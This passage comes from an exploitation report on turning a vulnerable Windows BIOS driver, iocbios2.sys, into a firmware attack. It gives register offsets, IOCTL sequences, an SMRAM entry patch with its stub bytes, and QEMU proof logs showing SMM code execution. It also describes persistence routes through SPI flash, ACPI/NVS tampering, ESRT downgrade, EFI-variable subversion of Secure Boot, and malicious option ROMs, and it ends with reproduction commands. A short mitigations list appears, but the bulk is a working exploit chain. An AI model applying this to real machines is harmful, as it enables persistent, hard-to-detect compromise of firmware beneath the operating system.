  R13 `+0xFF2C`, R12 `+0xFF34`, R11 `+0xFF3C`, R10 `+0xFF44`, R9 `+0xFF4C`, R8
  `+0xFF54`, RAX `+0xFF5C`, RCX `+0xFF64`, RDX `+0xFF6C`, RBX `+0xFF74`, RSP
  `+0xFF7C`, RBP `+0xFF84`, RSI `+0xFF8C`, RDI `+0xFF94`, RIP `+0xFFD8`, RFLAGS
  `+0xFFE8`, CR3 `+0xFFF0`, CR0 `+0xFFF8`. (SeaBIOS's older i64 layout places its
  0x200-byte state at `SMBASE+0xFE00` with SMM rev `+0xFE00+0xFC` and SMBASE
  `+0xFE00+0x100`.)
- Firmware relocates SMBASE into TSEG (coreboot: dynamic layout near TSEG top; EDK2:
  TSEG-based SMM core) or to legacy 0xA0000 (SeaBIOS `BUILD_SMM_ADDR=0xA0000`,
  entry `0xA8000`, state `0xAFE00`). x86 MSR `IA32_SMBASE` is `0x9E` (try reading via
  0x2444; may only be accessible in SMM).
- **SMRAM protection:** `SMRAMC` D_LCK freezes D_OPEN; SMRR MSRs `0x1F2` (base) and
  `0x1F3` (mask, lock bit11) constrain SMM memory/cache routing; coreboot writes SMRR
  and sets `SMRAM = D_LCK | G_SMRAME | C_BASE_SEG = 0x10 | 0x08 | 0x02 = 0x1A`.
  QEMU/SeaBIOS writes `0x0A` (no D_LCK), leaving SMRAM reopenable.

### 3.2 SMRAM opening / accessing strategies

1. **D_LCK = 0 (unlocked):** ECAM write to host bridge SMRAM:
   - Skylake+: byte `0:0.0 0x88` = `0x4A` → SMRAM open; access physical SMRAM/TSEG
     via 0x2450/0x2454 or 0x201C (D_OPEN exposes SMRAM; on hardware D_OPEN opens
     both legacy and TSEG; QEMU q35 exposes low 128 KiB at 0xA0000-BFFFF).
   - Older: SMRAM `0x9D` = 0x4A; ESMRAMC `0x9E` H_SMRAME/T_EN/TSEG_SZ for TSEG.
2. **D_LCK = 1 (normal commercial firmware):**
   - SMRAMC cannot reopen. Check whether **TSEG/TOLUD registers** are still writable
     (MSR 0x2E7 LT_LOCK_MEMORY bit0 maybe 0; SMRAM.D_LCK may or may not lock TSEG).
     If writable, move TSEG base/TOLUD to expose old TSEG as normal memory, patch/hook,
     restore. (Hardware experiment; high risk.)
   - Attack through **SMM handler interfaces**: patch ACPI NVS/GNVS fields or the
     SMM communication mailbox in normal RAM (e.g., EDK2 `SMM_COMMUNICATE` buffer,
     variable service buffer, S3 boot script, SmmFtw/SMMSTORE mailboxes), then trigger
     APM SMI 0xB2. Use 0x201C with port 0xB2 for atomic mailbox write + SMI.
   - Use known SMM vulnerabilities in the dumped firmware (SMM callout, unchecked
     NVS pointer/length, `SmmIsBufferOutsideSmmValid` bypass through MMIO/NVS, SMI
     command dispatch out-of-range). Dump the SPI flash first to reverse the exact
     SMM drivers and command layouts.
   - If SMM BWP/EISS enabled, an SMM code execution hook is also the clean path to
     perform flash writes.
3. **Locating SMM code/SMBASE:** open SMRAM (if possible), read TSEG/ASEG ranges via
   our arbitrary physical read, scan for the save-state revision (`0x30101`/`0x20064`)
   at `+0x2FC`/corresponding offset, or scan for SMM entry code at `SMBASE+0x8000`.
   Trigger a benign SMI first and diff SMRAM to find the save-state page; SMBASE can be
   read from the save-state SMBASE field or MSR 0x9E. In coreboot layout, TSEG base is
   known from TSEG register; handler/stub placement is computed from TSEG top and
   per-CPU stagger; in SeaBIOS/legacy, SMBASE=0xA0000 is fixed.

### 3.3 Direct SMM patch (live proof on QEMU q35 / SeaBIOS)

Our `fw_poc.c` implements the complete path on QEMU q35 with `smm=on`:

1. Open `\\.\iocbios2`, enable privileges, read MCHBAR.
2. Discover ECAM (Q35 `0xB0000000`), read host-bridge `0x9D` SMRAM and `0x9E`
   ESMRAMC, LPC `PMBASE`, and BIOS_CNTL via ECAM physical reads (0x2450 + MCHBAR
   retarget).
3. Write `0x4A` to SMRAM `0x9D` via ECAM (0x201C); read SMRAM at `0xA0000`/`0xA8000`
   via 0x2450; save SeaBIOS SMM entry at `0xA8000`.
4. Write a 16-bit SMM stub at `0xA9000`:
   `mov ax,0xB000; mov es,ax; mov byte [es:0],0x42; <original 8-byte SMI_INSN>`
   (writes marker to SMRAM `0xB0000`, then jumps to SeaBIOS `entry_smi` unchanged).
5. Patch entry `0xA8000` with far jump `EA 00 00 00 A9` (0xA900:0000).
6. Close SMRAM (`0x0A`); trigger APM SMI with OUT `0xB2 <- 0x00` via 0x2488.
7. Reopen SMRAM and read `0xB0000`; expect `0x42` (SMM executed our stub).

Result is captured in `qemu_havoc.txt` (see `fw_poc.iso` / `run.raw`). This proves the
whole chain using only iocbios2 IOCTLs (no helper driver) on emulated PCH. It is a
model for hardware: on a real machine, use ECAM to read SMRAMC/TSEG and patch the
actual firmware SMM entry; on locked firmware, replace step 3-5 with a handler-specific
SMM bug/mailbox route.

### 3.4 SMI triggers & atomic SMM primitives

- **APM SMI (0xB2):** `0x2488` 23-byte input:
  `in[4..5]=0xB2`, `in[6]=cmd`, `inlen=23`, out 8 bytes. Or `0x201C`: `in[0]=size`,
  `in[4]=0xB2`, `in[5]=cmd`, `in[6..]=data`; the physical write completes before
  the DPC's OUT, so data and SMI command are delivered together (proven in
  `emulator_proof.txt`: logs show `memcpy_s` → `KeInsertQueueDpc` → `OUT(0xB2,0xEB)`).
- **Enable SMI from I/O without port reads:** 0x2488 to `PMBASE+0x30` with low byte
  `0x33` (APMC_EN|SLP_SMI_EN|EOS|GBL_SMI_EN); optionally +0x31 `0x20` for TCO_EN and
  +0x33 `0x10` for ESPI. This writes the whole byte, so ensure other bits can be
  safely zero. PMBASE comes from ECAM config (LPC `0x40` or PMC `0x40`) and is
  16-bit reachable via 0x2488.
- **GBL_RLS:** 0x2488 to `PMBASE+0x04` with `0x04` triggers BIOS SMI (if BIOS_EN and
  GBL_SMI_EN); note it may clobber PM1_CNT other bits (SCI_EN etc.) — use carefully.
- **End-of-SMI:** firmware SMM handler writes EOS bit/clears SMI_STS; if we replace
  the handler with our own shellcode, it must clear SMI_STS (`PMBASE+0x34` write 1s)
  and/or EOS, and execute RSM, or the CPU may re-enter SMM/hang.
- **SMM code execution capabilities:** in SMM, physical memory and all chipset config
  are accessible, flash write protection may be bypassed, ACPI/EFI variables and NVS
  writable, and SMM can set `SMRAM`/`SMRR`/`BIOS_CNTL` etc. Use it to install a
  persistent hook in non-IBB flash (e.g., patch an SMM DXE driver's entry or add an
  SMI handler invoked by APM command) so it re-compromises SMRAM each boot.

---

## 4. ACPI, NVS, ESRT, EFI variables, option ROMs

### 4.1 ACPI tables / RSDP / MCFG / FADT

- RSDP signature `"RSD PTR "` (16-byte aligned) in `0xE0000-0xFFFFF` or EBDA (and
  UEFI may place in reserved memory); checksum; revision 2 has XSDT pointer at +0x18?
  (RSDP v2: 36 bytes, XSDT at offset 0x18, extended checksum). RSDT/XSDT entries point
  to tables (XSDT 64-bit).
- **MCFG:** header 0x24; entries at +0x2C: `u64 base`, `u16 seg`, `u8 start_bus`,
  `u8 end_bus`, `u32 reserved`. Gives ECAM base for our PCI config primitive.
- **FADT (FACP):** `SMI_CMD` at +0x30 (usually 0xB2), `ACPI_ENABLE` +0x34,
  `ACPI_DISABLE` +0x35, `PM1a_EVENT_BLOCK` +0x38, `PM1a_CONTROL_BLOCK` +0x40,
  `GPE0_BLOCK` +0x50, `X_DSDT` extended pointer etc. Use it to confirm APM port/value
  and PMBASE; Windows exposes the same via `GetSystemFirmwareTable('ACPI', ...)`.
- **Patch ACPI tables in RAM:** find DSDT/SSDT via FADT/RSDT; modify AML bytes,
  recompute table checksum at offset 9 (sum of table bytes = 0), keep OS from reloading
  old copy (write physical RAM used by OS; tables are in ACPI NVS/reserved region).
  Patching can alter `_INI`/device methods, add OperationRegion(SystemMemory) writes,
  or change SMI/EC behaviour. For persistence, patch tables stored in flash (if not
  BootGuard IBB) or have an SMM/DXE hook modify tables each boot.
- **ACPI NVS / GNVS:** DSDT `OperationRegion(\"NVS\", SystemMemory, base, len)` lives in
  normal physical memory; SMM C handlers keep a pointer to it (`gnvs` in coreboot
  `smm_runtime.gnvs_ptr`, EDK2 NVS equivalent). It is not protected from OS writes.
  Patch NVS fields (pointers, sizes, command indices) then trigger 0xB2; classic
  SMM-callout/mailbox attack. Locate NVS base by parsing DSDT AML (or scanning for
  known GNVS patterns from the dumped firmware).
- **SMM communication buffers (EDK2):** `SmmCommunication` / `gEdkiiPiSmmCommunication
  RegionTable`, `SmmVariableHandler`, `SmmFtw`, `SmmS3SaveState` buffers live in
  runtime/NVS memory; write with 0x201C and trigger SMI via 0xB2. These are the
  primary attack surface when SMRAM is locked.

### 4.2 ESRT

- ESRT (`EFI_SYSTEM_RESOURCE_TABLE` GUID `b122a263-3661-4f68-9929-78f8b0d62180`,
  UEFI 2.5; exposed by firmware/ACPI `"ESRT"` and Windows `EnumSystemFirmwareTables` /
  `GetSystemFirmwareTable`): table header 16 B
  (`FwResourceCount`, `FwResourceCountMax`, `u64 FwResourceVersion=1`) followed by
  entries of 40 B (`EFI_GUID FwClass`[16], `FwType`, `FwVersion`,
  `LowestSupportedFwVersion`, `CapsuleFlags`, `LastAttemptVersion`,
  `LastAttemptStatus`).
- **Weaponization:** patch ESRT in memory/flash to (a) lower `LowestSupportedFwVersion`
  so Windows accepts an older signed capsule (downgrade to vulnerable firmware),
  (b) set `CapsuleFlags`/versions to steer update acceptance, (c) enumerate FwClass
  GUIDs to target OEM firmware components. Pair with `UpdateCapsule`/
  `OsIndications` EFI variable and Windows Firmware Update API. LastAttempt fields can
  mask prior failed attempts to make repeated attempts. Persistence depends where ESRT
  lives (often generated from firmware FV/ACPI table; patch flash copy if unverified).

### 4.3 EFI variables / boot policy persistence

- UEFI variables (BootOrder, BootNext, DriverOrder/Driver####, OsIndications, PK/KEK/
  db/dbx, SecureBoot, Setup) live in SPI flash NVRAM (variable store in FV). Windows
  accesses them via `SetFirmwareEnvironmentVariableEx` (requires
  `SeSystemEnvironmentPrivilege`, which the driver gate already accepts) or SMM
  variable services.
- **Attack paths:**
  - Set `Driver####`/`DriverOrder` to load an attacker UEFI driver at next boot
    (Secure Boot requires signed driver or db insertion); `BootNext`/`BootOrder` to
    boot custom loader; `OsIndications` to launch capsule update.
  - **SMM variable service attack:** OS writes a communication buffer + triggers SMI
    (via APM 0xB2/SMM communicate); patch the buffer/NVS to exploit SMM var handler
    (buffer validation holes, attribute/name/size confusion) or to write variables
    bypassing normal auth checks. Use the 0x201C atomic write+SMI primitive.
  - **Direct flash variable edit:** if WPD unlocked, edit NVRAM variable store;
    authenticated variable headers/attributes may still be consumed without re-check
    on read (verify on target); can bypass Secure Boot db/dbx auth by direct flash
    write or SMM execution.
- **Secure Boot** and **BootGuard** are independent: BootGuard protects IBB in flash;
  Secure Boot protects boot images via db; modifying EFI vars can subvert Secure Boot
  even with intact BootGuard.

### 4.4 Option ROM / legacy memory (`0xA0000-0xFFFFF`, PAM)

- PAM0-6 at `0:0.0 0x80..0x86` control 0xC0000-0xFFFFF read/write routing between
  flash and DRAM shadow. Write DRAM shadow through PAM; map with PAM nibble `0x3`
  (RE+WE) to DRAM. Scan at 2 KiB boundaries for option ROM signature `0x55AA`, size
  in 512-byte blocks at +2, entry point far call at +3 (init). BIOS/CSM executes option
  ROMs before OS.
- **Attack:** write malicious option ROM to DRAM shadow (current boot) and/or SPI
  flash option ROM area (persistent; outside IBB); set PAM to shadow; reboot/CSM
  executes it. On UEFI-only fast boot, legacy option ROMs may not run; UEFI option
  ROMs (EFI driver in flash FV) are another non-IBB target. Also 0xF0000 BIOS shadow
  (PAM0 bits7:4) can be manipulated; SMM can run code from legacy area if desired.

---

## 5. Dynamic proofs vs static reasoning

### 5.1 Unicorn proofs (`fw_emu_proof.py`, `emulator_proof.txt`)

All four proofs ran on the real `iocbios2.sys` x64 image with mocked kernel APIs
and a physical-memory model (`ioc_emu_fw.py` extends the package emulator with sparse
physical memory, PCI config slots, and OUT logging):

1. **0x2018 destructive cached read:** target `0x7E000000` initialized `a0a1...`,
   seed `1011...`; after call target becomes `1011...`, output `1011...` (old bytes
   lost). PASS.
2. **0x201C + SMI OUT:** target `0x7E008000`, payload `b0 01 c3 ...`, port `0xB2`,
   value `0xEB`; target updated and OUT log `[(0xB2,1,0xEB)]`; log order
   `memcpy_s` → `KeInsertQueueDpc` → `OUT`. PASS.
3. **0x2450 arbitrary read via MCHBAR rewrite:** base `0x7E118000`, selector 8
   (`start=0x7E11DE08`), target `0x7E123456`, len `0x5656`; got expected
   `efbeadde11223344`, target unchanged after read (non-destructive). PASS.
4. **0x2454 write + selector fallthrough:** selector 11 wrote target;
   selector 0 returned `0xC0000022`, no write. PASS.

### 5.2 QEMU q35 / WinPE live proof — **PASS**

`fw_poc.c` → `fw_poc.exe` replaces `ioc_poc.exe` inside the WinPE WIM
(`boot_work.wim`), packaged into `fw_poc.iso`; booted with:
```
qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max \
  -machine q35,smm=on -drive file=run.raw,format=raw,if=ide,index=0 \
  -cdrom fw_poc.iso -boot d -display none -monitor none -no-reboot -net none \
  -serial none
```
Result text was written by WinPE `startnet.cmd` to `HAVOC.TXT` on the FAT result
disk and is preserved as `qemu_havoc.txt`. Exact key output:

```
host bridge 0:0.0 cfg 0x48 (MCHBAR) initial = 0x0000000000000000
  candidate ECAM 0xb0000000 -> bytes 8680c029...
ECAM base = 0xb0000000
host bridge 0x9D SMRAM=0x0a 0x9E ESMRAMC=0x38
PCH LPC 0:31.0 PMBASE(@0x40)=0x00000601
phys 0xA0000 before D_OPEN: aa7312ffaa7312ffaa7312ffaa7312ff
SMRAMC after write 0x4A = 0x4a
SMRAM 0xA0000 after D_OPEN: 100093c0ffffffff000000000000000008009bc0ffffffff0000000000000000
SMRAM codeentry 0xA8000 (orig): 8cc8ea6ed000f000
SMRAM marker 0xB0000 before SMI = 0x00
SMRAM stub at 0xA9000: b800b08ec026c6060000428cc8ea6ed000f000
SMRAM codeentry 0xA8000 (patched): ea000000a900f000
SMRAMC closed = 0x0a
triggering APM SMI: OUT 0xB2 <- 0x00
SMI returned
SMRAM marker 0xB0000 after SMI = 0x42 (expected 0x42)
RESULT: SMM code execution from patched SMRAM = PASS
restored original SMM codeentry
host bridge 0x48 restored to 0x0000000000000000
```

This dynamically proves, on the real driver inside WinPE on QEMU q35 with SMM:
- ECAM discovery and MCHBAR retargeting via only 0x201C/0x244C/0x2450 IOCTLs;
- reading Q35 host-bridge SMRAM (0x9D=0x0A) and ESMRAMC (0x9E=0x38), LPC PMBASE
  (0x600, register reads 0x601 with RTE bit0), and probe of LPC 0xDC;
- D_OPEN (0x4A) exposes SMRAM at 0xA0000/0xA8000 (with closed state showing VGA
  memory `aa7312ff...` and open state showing the SeaBIOS SMM layout);
- original SeaBIOS SMI entry bytes `8c c8 ea 6e d0 00 f0` (`mov ax,cs; ljmp
  f000:d06e`), replaced with a far jump to our stub at `0xA900:0`;
- closing SMRAM, triggering an APM SMI through 0x2488 `OUT 0xB2 <- 0x00`, and
  observing our SMM stub's marker `0x42` at SMRAM `0xB0000` after reopening SMRAM.
The stub then executes the saved original SMI_INSN, so SeaBIOS's handler and RSM
complete normally. (On real locked firmware, replace D_OPEN entry patch with the
locked-SMRAM paths of §3.2; on non-SeaBIOS firmware, locate SMBASE/save-state by
scanning TSEG and patch the actual SMM entry.)

### 5.3 Statically reasoned / to validate on hardware

- TSEG relocation attack when `MSR 0x2E7` LT_LOCK_MEMORY is clear (needs hardware).
- Reading MSR 0x9E SMBASE outside SMM via 0x2444.
- SMRR unlock / SMRAM access via SMRR manipulation (unproven).
- Exact BootGuard IBB boundaries on the target OEM BIOS; parse BPM externally.
- SMM variable/Ftw/NVS handler exploitation is firmware-specific (reverse dumped
  firmware first).
- ESRT/EFI variable effect depends on Windows/UEFI implementation and firmware update
  policy; test in disposable VM/hardware.

---

## 6. Risks, assumptions, Windows-version / mitigation notes

- **Assumptions:** x86-64 Intel client platform with PCH in Skylake..Coffee Lake
  family (XTU INF lists Family 6 models 26/30/37/42/44/45/58/60/61/62/63/69/70/71/
  78/79/85/94/142/158/165 — Sandy Bridge through Coffee Lake/Comet Lake). The exact
  PCH generation must be confirmed by reading LPC/SPI device IDs via ECAM (and DMI);
  register offsets differ on older PCH (see §2). Driver gate must be passed (existing
  kernel patch or privileges).
- **Risks:** retargeting MCHBAR while the OS/PMC accesses MCHBAR (thermal/power
  management) can cause side effects/hang; keep window short and restore original.
  ECAM writing host bridge/TSEG can hang if wrong address or if TSEG is locked.
  Opening/closing SMRAM with D_OPEN under load may race SMM. Triggering SMI with a
  malformed handler can SMI-storm/hang; always ensure SMI_STS/EOS cleared. Physical
  reads across MMIO holes can return 0xFF or side effects (HPET/LAPIC/ECAM); use
  known mappings. SMM handler changes may be detected by firmware/SMM monitors or
  TPM measurements; some systems clear TSEG at S3? Recheck after resume.
- **Mitigations:** correct driver would validate physical addresses/lengths, avoid
  MCHBAR-retargetable reads, use read-only or locked host bridge config, bound
  mapping sizes, fix 0x2018 semantics; firmware should set SMRAM.D_LCK, lock TSEG/
  TOLUD (MSR 0x2E7), lock SMRR, set BIOS_CNTL BILD, SMI_LOCK, GEN_PMCON_B locks,
  CF9_LOCK, SPI FLOCKDN/PR/DLOCK, enable BootGuard Verified Boot + PFR, clear
  unnecessary SMI enables, validate SMM communication buffers, enable SMM code access
  check, and avoid legacy SMM handlers. Firmware updates may re-lock/restore state.
- **Windows specifics:** Tested driver behavior from WinPE 10 build 19041.1; user-mode
  ECAM/ACPI reads use standard Win32 APIs; kernel physical maps (`MmMapIoSpace`) require
  nonpaged IRQL (driver handles via DPC in many paths). PatchGuard sees kernel code
  patches; firmware/SMM path does not require kernel text patch except privilege gate
  bypass if needed. On modern Windows, UEFI Secure Boot + TPM measurements may detect
  firmware changes; Secure Boot does not verify SMM/IBB directly (BootGuard does).
- **New bugs / corrections found here:**
  - 0x2018 cached "read" is actually a destructive seed write+read (not previously
    called out in the existing vulnerability catalogue).
  - 0x2018/0x201C implicit 1-byte OUT side effect (port/value fields) — enables
    atomic physical-write+SMI and hidden I/O side effects.
  - 0x2450/0x2454 MCHBAR-retarget arbitrary 39-bit physical read/write; 0x2454
    selector fallthrough (confirmed with verifier) and 0x2454 arbitrary length.
  - 0x201C port is only 8-bit (`buf[4]`), whereas 0x2484/0x2488 have 16-bit port.
  - Cross-reference: 0x2454/0x2464 first-pool leak on second alloc failure; 0x244C
    HalGetBusData failure leaves stale buffer with success; `0x89FF2004` returns
    6.5.1.4 vs StringTable 6.5.4.1.

---

## 7. Reproduction

```sh
cd /Users/int/.../weaponization/firmware-smm
# Unicorn proofs
/Users/int/.prime/agent/kernel-venv/bin/python fw_emu_proof.py   # or python3 with unicorn+pefile
cat emulator_proof.txt
# Build the Windows QEMU PoC
x86_64-w64-mingw32-gcc -O2 -static -o fw_poc.exe fw_poc.c -ladvapi32
# Rebuild WinPE ISO (replacing /ioc/ioc_poc.exe in boot.wim)
wimlib-imagex update boot_work.wim 1 --command='add fw_poc.exe /ioc/ioc_poc.exe'
# (iso_tree/sources/boot.wim = boot_work.wim; then xorrisofs as in package README)
# Run QEMU q35 + SMM
cp ../../boot/iocdata_base.raw run.raw
qemu-system-x86_64 -accel tcg,thread=multi -smp 2 -m 2048 -cpu max \
  -machine q35,smm=on -drive file=run.raw,format=raw,if=ide,index=0 \
  -cdrom fw_poc.iso -boot d -display none -monitor none -no-reboot -net none
# Read HAVOC.TXT from run.raw (hdiutil attach -imagekey diskimage-class=CRawDiskImage ...)
```
(Paths above: package root is `ioc_vuln_poc/`; our files are in `weaponization/firmware-smm/`.)

## 8. References used

- Package `README.md`, `docs/iocbios2_exploitation_report.md`, `src/ioc_poc.c`,
  `src/ioc_emu.py`, `target/iocbios2.c`.
- Coreboot: `src/soc/intel/skylake/include/soc/systemagent.h` (MCHBAR/GGC/PCIEXBAR/
  PAM/TSEG/TOLUD), `include/soc/pci_devs.h`, `include/soc/pm.h`, `include/soc/pmc.h`,
  `common/block/fast_spi/fast_spi_def.h`, `fast_spi.c`, `common/block/lpc/lpc_def.h`,
  `common/block/smm/smihandler.c`, `cpu/intel/smm/gen1/smmrelocate.c`,
  `include/cpu/intel/em64t101_save_state.h`, `southbridge/intel/common/spi.c`,
  `common/finalize.c`.
- Linux `drivers/spi/spi-intel.c` / `spi-intel-pci.c`.
- Flashrom `chipset_enable.c` (PCH generation, BIOS_CNTL/GCS/BBS details),
  `include/hw/southbridge/ich9.h` QEMU constants.
- QEMU `hw/pci-host/q35.c`, `hw/pci/pci-host/q35.h`, `hw/isa/lpc_ich9.c`,
  `hw/acpi/ich9.c`, `hw/isa/apm.c`, `hw/pci-host/pam.c`.
- SeaBIOS `src/fw/smm.c`, `src/romlayout.S` (`entry_smi`), `src/config.h`.
- UEFI ESRT header (`MdePkg/Include/Guid/SystemResourceTable.h`), coreboot FIT types
  (`util/cbfstool/fit.h`).
